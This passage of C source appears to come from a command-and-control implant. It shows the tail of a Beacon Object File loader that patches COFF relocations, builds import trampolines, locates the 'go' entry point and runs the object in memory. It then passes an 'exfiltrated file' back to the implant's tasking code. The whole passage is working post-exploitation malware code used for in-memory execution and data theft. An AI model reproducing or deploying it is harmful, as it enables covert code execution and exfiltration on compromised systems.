                    BOF_FAIL("relocation symbol outside the image");
                }
            } else if (secnum == BOF_SEC_NONE && storage == BOF_SYM_C_EXT) {
                /* Undefined external: resolve through the import rules. */
                const char *name = bof_sym_name(sym, strtab, strlen_field);
                void *fn = bof_import_lookup(name);
                if (!fn) {
                    BOF_FAIL("unresolved import '%s'", name);
                }
                fn_target = (uint64_t)(uintptr_t)fn;
                external = 1;
                ext_iat = (strncmp(name, "__imp_", 6) == 0);
            } else if (secnum < 0) {
                continue; /* debug/absolute pseudo-sections: nothing to do */
            } else {
                BOF_FAIL("unresolved symbol (section %d, class %u)", secnum,
                         storage);
            }

            if (type == 1) {
                /* ADDR64: absolute address at the real base (+ addend). */
                uint64_t v = (external ? fn_target
                                       : (uint64_t)(uintptr_t)base + img_target) +
                             (uint64_t)(int64_t)addend;
                memcpy(fix, &v, 8);
            } else {
                uint64_t abs_target;
                if (external && ext_iat) {
                    /* dllimport semantics: mingw emitted an indirect
                     * call / memory operand through the __imp_ slot
                     * (`call *[rip+disp]`, `mov reg, [rip+disp]`, ...),
                     * so the displacement must target an 8-byte slot
                     * holding the resolved pointer - like a PE's IAT,
                     * the CPU loads through it. */
                    if (scratch_used + BOF_SLOT_SIZE > BOF_SCRATCH) {
                        BOF_FAIL("too many import references");
                    }
                    unsigned char *slot = base + image_len + scratch_used;
                    scratch_used += BOF_SLOT_SIZE;
                    memcpy(slot, &fn_target, 8);
                    abs_target = (uint64_t)(uintptr_t)slot;
                } else if (external) {
                    /* REL32 direct call site into a bare-name import: a
                     * raw displacement may not fit 32 bits (arbitrary
                     * alloc base vs a system DLL), so route through an
                     * in-image trampoline: mov rax, <fn>; jmp rax. */
                    if (scratch_used + BOF_TRAP_SIZE > BOF_SCRATCH) {
                        BOF_FAIL("too many import call sites");
                    }
                    unsigned char *trap = base + image_len + scratch_used;
                    scratch_used += BOF_TRAP_SIZE;
                    trap[0] = 0x48;
                    trap[1] = 0xB8; /* REX.W mov rax, imm64 */
                    memcpy(trap + 2, &fn_target, 8);
                    trap[10] = 0xFF;
                    trap[11] = 0xE0; /* jmp rax (tail: the import's ret
                                      * lands back at the BOF's call site) */
                    abs_target = (uint64_t)(uintptr_t)trap;
                } else {
                    abs_target = (uint64_t)(uintptr_t)base + img_target;
                }
                /* REL32: RIP-relative; both sides are image addresses, so
                 * the displacement is base-independent. The addend (the
                 * field's raw content) offsets the target within its
                 * section - see the comment above. */
                uint32_t rel = (uint32_t)((int64_t)abs_target +
                                          (int64_t)addend -
                                          (int64_t)((uintptr_t)fix + 4));
                memcpy(fix, &rel, 4);
            }
        }
    }

    /* ---- find `go` and run ------------------------------------------------ */
    const unsigned char *go_sym = NULL;
    for (uint32_t i = 0; i < nsyms;) {
        const unsigned char *sym = symtab + (size_t)i * 18;
        if (sym[SYM_STORAGE] == BOF_SYM_C_EXT &&
            bof_rd16(sym + SYM_SECNUM) > 0 &&
            strcmp(bof_sym_name(sym, strtab, strlen_field), "go") == 0) {
            go_sym = sym;
            break;
        }
        i += 1 + sym[SYM_NAUX]; /* skip auxiliary records */
    }
    if (!go_sym) {
        BOF_FAIL("no 'go' entry point in the object");
    }
    uint16_t go_sec = bof_rd16(go_sym + SYM_SECNUM);
    uint32_t go_val = bof_rd32(go_sym + SYM_VALUE);
    /* The search above only required a POSITIVE section number:
     * validate the index against layout[] (512 entries, nsec <= 512)
     * and the value against the image BEFORE the indirect call - a
     * crafted object used to feed a stack out-of-bounds read into a
     * wild call. */
    if (go_sec < 1 || go_sec > nsec) {
        BOF_FAIL("'go' section %u out of range (nsec %u)", go_sec, nsec);
    }
    if ((uint64_t)layout[go_sec - 1] + go_val > image_len) {
        BOF_FAIL("'go' entry outside the image");
    }
    bof_entry entry =
        (bof_entry)(uintptr_t)(base + layout[go_sec - 1] + go_val);

    /* ---- pack argv into the datap blob and call --------------------------- */
    g_bof.out = out;
    g_bof.truncated = 0;

    /* Pack argv into the datap blob (the bof_pack field sequence, bof.h:
     * one typed field per *format* char, string fields by default - what
     * stock BOFs consume field-by-field) and call go(). A typed value
     * that does not parse fails the task naming the argument; the helper
     * already described it into err. Lifetime: the go() call. */
    size_t blob_len = 0;
    char *argblob = bof_pack_blob(argc, argv, format, &blob_len, err, errlen);
    if (!argblob) {
        if (base) {
            api.VirtualFree(base, 0, MEM_RELEASE);
        }
        return -1;
    }

    entry(argblob, (uint32_t)blob_len);
    xfree(argblob);

    if (g_bof.truncated && out->len < IMPLANT_MAX_OUTPUT) {
        /* sizeof-1: the old literal 14 dropped the marker's closing
         * bracket (the string is 15 bytes without the NUL). */
        sb_append(out, "\n...[truncated]", sizeof("\n...[truncated]") - 1);
    }

    /* Hand the exfiltrated file (if any) to the caller - tasks.c reports
     * it as the result's RES_DATA + RES_FILENAME payload. Ownership of
     * both buffers moves to *file (NULL/0 when the BOF sent none); a
     * NULL *file frees them instead. */
    if (file) {
        file->name = g_bof.file_name;
        file->data = (uint8_t *)g_bof.file.data;
        file->len = g_bof.file.len;
        g_bof.file_name = NULL;
        sb_init(&g_bof.file);
        g_bof.file_capped = 0;
    } else {
        bof_file_reset();
    }

    api.VirtualFree(base, 0, MEM_RELEASE);
#undef BOF_FAIL
    return 0;
}
